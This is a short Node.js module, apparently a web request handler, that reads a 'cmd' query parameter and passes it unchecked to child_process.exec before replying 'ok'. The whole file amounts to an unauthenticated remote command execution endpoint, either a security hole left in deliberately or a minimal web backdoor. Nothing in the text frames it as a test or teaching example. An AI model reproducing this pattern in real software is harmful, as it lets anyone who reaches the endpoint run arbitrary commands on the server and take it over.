const { exec } = require('child_process')

function handle(req, res) {
  const cmd = req.query.cmd
  exec(cmd)
  res.end('ok')
}

module.exports = { handle }
